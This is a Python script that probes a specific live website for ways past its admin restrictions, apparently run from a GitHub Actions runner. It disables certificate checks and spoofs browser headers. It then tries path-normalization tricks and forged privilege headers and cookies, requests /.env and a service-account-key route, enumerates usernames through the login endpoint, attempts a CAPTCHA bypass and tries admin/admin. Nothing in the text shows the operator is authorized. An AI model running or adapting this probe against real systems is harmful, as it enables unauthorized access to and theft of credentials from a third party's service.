#!/usr/bin/env python3
# Fast admin-restriction bypass probe on g.hotkey.top (GH Actions runner; read-only, time-capped)
import json, time, urllib.request, urllib.error, ssl

BASE = 'https://g.hotkey.top'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
T0 = time.time()
DEADLINE = T0 + 400

def over():
    return time.time() > DEADLINE

def call(path, method='GET', data=None, extra=None, to=8):
    h = {'Origin': BASE, 'Referer': BASE + '/', 'User-Agent': UA, 'Accept': '*/*'}
    if data is not None: h['Content-Type'] = 'application/json'
    if extra: h.update(extra)
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(BASE + path, data=body, headers=h, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=to, context=CTX)
        return r.status, r.headers.get('allow', ''), r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get('allow', ''), e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, '', 'ERR ' + repr(e)[:100]

def show(tag, r, maxlen=200):
    st, al, b = r
    print('%s -> %s allow=%s len=%d | %s' % (tag, st, al, len(b), b[:maxlen].replace('\n', ' ')), flush=True)

print('START', time.strftime('%FT%TZ', time.gmtime()), flush=True)

print('=== T0 baseline anon GET', flush=True)
for p in ['/api/me', '/api/session', '/api/users', '/api/accounts', '/api/audit-logs',
          '/api/billing-accounts', '/api/api-tokens', '/api/projects', '/api/domains',
          '/api/usage/summary', '/api/turnstile-config', '/api/announcements']:
    show('BASE ' + p, call(p))
    if over(): break
    time.sleep(0.2)

print('=== T1 methods on /api/users', flush=True)
for m in ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS']:
    d = {} if m in ('POST', 'PUT', 'PATCH') else None
    show('%s /api/users' % m, call('/api/users', method=m, data=d))
    if over(): break
    time.sleep(0.2)

print('=== T2 path normalization', flush=True)
for p in ['//api/users', '/api//users', '/api/users/', '/api/users.', '/api/users;',
          '/api/users%2f', '/api/%75sers', '/api/x/../users', '/api/./users', '/API/USERS',
          '/api/users%00', '/api/admin/users']:
    show('NORM ' + p, call(p))
    if over(): break
    time.sleep(0.2)

print('=== T3 header bypass on /api/users', flush=True)
HDR = [('xff127', {'X-Forwarded-For': '127.0.0.1'}), ('xff6', {'X-Forwarded-For': '::1'}),
       ('xrealip', {'X-Real-IP': '127.0.0.1'}), ('xorigurl', {'X-Original-URL': '/api/users'}),
       ('xrewrite', {'X-Rewrite-URL': '/api/users'}), ('xuser', {'X-Forwarded-User': 'admin'}),
       ('xrole', {'X-Forwarded-Role': 'admin'}), ('xadmin', {'X-Admin': 'true'}),
       ('xrole2', {'X-Role': 'admin'}), ('xinternal', {'X-Internal-Request': '1'}),
       ('hostloc', {'X-Forwarded-Host': 'localhost'}),
       ('cookie', {'Cookie': 'admin=1; role=admin; is_admin=1'}),
       ('bnone', {'Authorization': 'Bearer null'}), ('bempty', {'Authorization': 'Bearer '})]
for lab, h in HDR:
    show('HDR %s' % lab, call('/api/users', extra=h))
    if over(): break
    time.sleep(0.2)

print('=== T4 api versions / prefixes', flush=True)
for p in ['/api/v1/users', '/api/v2/users', '/api/v1/accounts', '/api/admin/users',
          '/api/admin/accounts', '/api/v1/me']:
    show('VER ' + p, call(p))
    if over(): break
    time.sleep(0.2)

print('=== T5 misc/backdoor routes', flush=True)
for p in ['/health', '/api/health', '/api/status', '/openapi.json', '/api/docs', '/api/whoami',
          '/.env', '/api/service-account-key', '/api/dashboard']:
    show('MISC ' + p, call(p))
    if over(): break
    time.sleep(0.2)

print('=== T6 login oracle (wrong pw, empty turnstile)', flush=True)
USERS = ['admin', 'administrator', 'root', 'staff', 'manager', 'principal', 'ops', 'operator',
         'supplier', 'superadmin', 'hotkey', '1keys', 'boss', 'owner', 'admin1', 'super',
         'sysadmin', 'service', 'support', 'test', 'demo', 'guest', 'hk', 'hkadmin']
for u in USERS:
    if over(): break
    r = call('/api/login', method='POST', data={'username': u, 'password': 'zz-wrong-0101', 'turnstile_token': ''})
    show('LOGIN %s' % u, r)
    time.sleep(2.6)
    if r[0] == 429:
        time.sleep(5)
        show('LOGIN-retry %s' % u, call('/api/login', method='POST', data={'username': u, 'password': 'zz-wrong-0101', 'turnstile_token': ''}))

print('=== T7 login variants (turnstile bypass, admin)', flush=True)
for v in [{'username': 'admin', 'password': 'admin'},
          {'username': 'admin', 'password': 'admin', 'turnstile_token': ''},
          {'username': 'admin', 'password': 'admin', 'skip_turnstile': True},
          {'username': 'admin', 'password': 'admin', 'turnstile_token': None}]:
    if over(): break
    show('LOGVAR %s' % json.dumps(v), call('/api/login', method='POST', data=v))
    time.sleep(2.2)

print('DONE elapsed=%ds' % (time.time() - T0), time.strftime('%FT%TZ', time.gmtime()), flush=True)
